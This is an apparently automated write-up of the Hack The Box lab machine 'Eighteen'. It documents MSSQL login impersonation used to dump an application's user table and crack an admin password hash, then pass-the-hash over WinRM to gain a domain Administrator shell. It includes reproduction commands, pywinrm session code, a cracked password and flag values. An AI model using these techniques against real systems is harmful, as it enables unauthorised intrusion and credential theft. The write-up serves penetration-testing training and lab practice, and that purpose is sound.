# Eighteen (HTB machine 805)

- **Difficulty** 45 (Easy), Windows
- **Started** 2026-11-27T12:27:34Z, IP `10.129.138.111`
- **ArTeX task** 132
- **User flag** `1c2edb4b7f9fc60b812b3d574d2f884c` — accepted
- **Root flag** `76d0e941a56816d641563b43ebd40790` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 192 blobs referencing `10.129.138.111`.
- ArTeX task `132`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — MSSQL IMPERSONATE privilege escalates low-priv login kevin to appdev, exposing financial_planner users table and admin password hash (finding #264, `privilege_escalation`)
  - **critical** — Domain Administrator NTLM hash accepted by WinRM (pass-the-hash) -> full domain compromise and root.txt (finding #265, `pass_the_hash`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.138.111 (DC01.eighteen.htb, EIGHTEEN domain), Windows Server 2025 Datacenter DC. (finding #264)
- Service: MSSQL 2022 RTM 16.0.1000.6 (Developer Edition, 64-bit) on TCP/1433. (finding #264)
- Principals: login kevin (grantee of IMPERSONATE), login appdev (impersonated principal, major_id = 268, SQL login created 2025-09-12). (finding #264)
- Data: database financial_planner, table dbo.users (id, full_name, username, email, password_hash, is_admin, created_at), plus incomes, expenses, allocations, analytics, visits. (finding #264)
- Related surface used downstream: WinRM TCP/5985 (NTLM), web app http://eighteen.htb (Flask financial planner). (finding #264)
- The same table holds live web-app registrations (rows such as sstiuser / {{7*7}}), i.e. it is the application's real user store. (finding #264)
- Asset: 10.129.138.111 — Windows Server / DC, hostname DC01, NetBIOS/DNS domain EIGHTEEN / eighteen.htb. (finding #265)
- Interface: WinRM / WSMan, http://10.129.138.111:5985/wsman, NTLM (transport='ntlm'). Advertised by nmap as 5985/tcp open http Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP). (finding #265)
- Account: EIGHTEEN\Administrator (built-in domain Administrator, RID 500). (finding #265)
- Credential form: NT hash <hex omitted>, sent as <hex omitted>:<hex omitted>. (finding #265)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #264 (high, `privilege_escalation`) — MSSQL IMPERSONATE privilege escalates low-priv login kevin to appdev, exposing financial_planner users table and admin password hash**
- **Attack path:** On the MSSQL instance at 10.129.138.111:1433, the SQL login kevin (member of public only, IS_SRVROLEMEMBER('sysadmin') = 0) has been granted IMPERSONATE on the login appdev. Issuing EXECUTE AS LOGIN='appdev' switches the session to appdev, which can read the financial_planner database; the dbo.users table exposed the admin account's Werkzeug PBKDF2-SHA256 hash, whose plaintext (iloveyou1, verified by recomputing the digest) is the Windows/domain password later accepted by WinRM for domain user adam.scott.
- **Reproduction / commands:** (1) Confirm the login is unprivileged and identify the impersonation grant: python3 mssql.py "SELECT SYSTEM_USER as su, IS_SRVROLEMEMBER('sysadmin') as sa, IS_SRVROLEMEMBER('public') as pub" \ "SELECT * FROM sys.server_permissions p JOIN sys.server_principals pr ON … (2) Switch context to the impersonated login and list what it reaches: python3 mssql.py "EXECUTE AS LOGIN = 'appdev'; SELECT SYSTEM_USER AS su, IS_SRVROLEMEMBER('sysadmin') as sa; SELECT name FROM financial_planner.sys.tables" Expected: {'su': 'appdev', 'sa': 0} and the … (3) Dump the user store (the disclosure): python3 mssql.py "EXECUTE AS LOGIN='appdev'; SELECT id, full_name, username, email, is_admin, password_hash FROM financial_planner.dbo.users" | head -60 Expected: rows including {'id': 1002, 'username': 'admin', 'is_admin': 1 … (4) Convert the Werkzeug hash to plaintext by recomputation: python3 -c "import hashlib; print(hashlib.pbkdf2_hmac('sha256', b'iloveyou1', b'AMtzteQIG7yAbZIa', 600000).hex())" Expected: <hex omitted>. (Equivalent offline approach for an unknown password: <redacted> -m …

**Finding #265 (critical, `pass_the_hash`) — Domain Administrator NTLM hash accepted by WinRM (pass-the-hash) -> full domain compromise and root.txt**
- **Attack path:** The Domain Controller DC01 of eighteen.htb (10.129.138.111) exposes WinRM on TCP/5985, and its NTLM authentication accepts a pass-the-hash login using only the domain Administrator account's NT hash — no password and no LM hash knowledge are required. A single pywinrm session built from that hash returns an EIGHTEEN\administrator command/PS shell, from which both challenge flags were read.
- **Reproduction / commands:** (1) Confirm the exposed WinRM endpoint (from the engagement's port scan; 80/IIS, 1433/MSSQL and 5985/WinRM were open): nmap -Pn -n -sV -p1433,5985 10.129.138.111 (2) From a host with pywinrm installed, open a WinRM NTLM session supplying the LM:NT pair (the empty LM hash is <hex omitted>): NTH = '<hex omitted>' LM = '<hex omitted>' s = winrm.Session('http://10.129.138.111:5985/wsman', auth=('EIGHTEEN\\Administrator' … (3) Verify identity and privilege tier: r = s.run_cmd('cmd /c whoami & whoami /priv'); print(r.std_out.decode()) (4) Read both challenge files: ps = r''' Write-Output "USERFILE:"; Get-Content C:\Users\adam.scott\Desktop\user.txt Write-Output "ROOTFILE:"; Get-Content C:\Users\Administrator\Desktop\root.txt ''' print(s.run_ps(ps).std_out.decode())

### Privilege escalation

- **Finding #264 (high) — MSSQL IMPERSONATE privilege escalates low-priv login kevin to appdev, exposing financial_planner users table and admin password hash:** On the MSSQL instance at 10.129.138.111:1433, the SQL login kevin (member of public only, IS_SRVROLEMEMBER('sysadmin') = 0) has been granted IMPERSONATE on the login appdev. Issuing EXECUTE AS LOGIN='appdev' switches the session to appdev, which can read the financial_planner database; the dbo.users table exposed the admin account's Werkzeug PBKDF2-SHA256 hash, whose plaintext (iloveyou1, verified by recomputing the digest) is the Windows/domain password later accepted by …
- **Finding #265 (critical) — Domain Administrator NTLM hash accepted by WinRM (pass-the-hash) -> full domain compromise and root.txt:** The Domain Controller DC01 of eighteen.htb (10.129.138.111) exposes WinRM on TCP/5985, and its NTLM authentication accepts a pass-the-hash login using only the domain Administrator account's NT hash — no password and no LM hash knowledge are required. A single pywinrm session built from that hash returns an EIGHTEEN\administrator command/PS shell, from which both challenge flags were read.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 805).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=132` has status `done`, completed `2026-11-27T12:44:36.549689+00:00`.
- Findings recorded for this task: 2 (finding IDs #264, #265).
- Measured impact recorded in finding reports: #264: Database reach: 5 databases listed from the kevin session (master, tempdb, model, msdb, financial_planner), and within financial_planner 6 user tables (users, incomes, expenses, allocations, analytics, visits) plus 7 columns on users were enumerated through the impersonated … | #265: 2 of 2 required flag files were read end-to-end with the pass-the-hash session: C:\Users\adam.scott\Desktop\user.txt → <hex omitted>, and C:\Users\Administrator\Desktop\root.txt → <hex omitted>. A recursive Get-ChildItem C:\Users -Recurse -Include user.txt,root.txt returned …

### Source references

- Queue entry: `notes/queue.json` (id 805, slug `eighteen-805`, state `solved`, retired `true`).
- Task record: `data/tasks/132/` (18 files; task name `HTB Eighteen (10.129.138.111)`).
- Local ARTEX task DB findings: #264, #265.
- Captured transcripts: `data/transcripts/conv-265.jsonl`, `data/transcripts/conv-266.jsonl`, `data/transcripts/exp132-planner.jsonl`, `data/transcripts/exp132-worker-i1684.jsonl`, `data/transcripts/exp132-worker-i1691.jsonl`, `data/transcripts/exp132-worker-i1693.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 192 blobs referencing `10.129.138.111`.
- Historical ARTEX run log: `.work/logs/box-805.log` (main checkout).
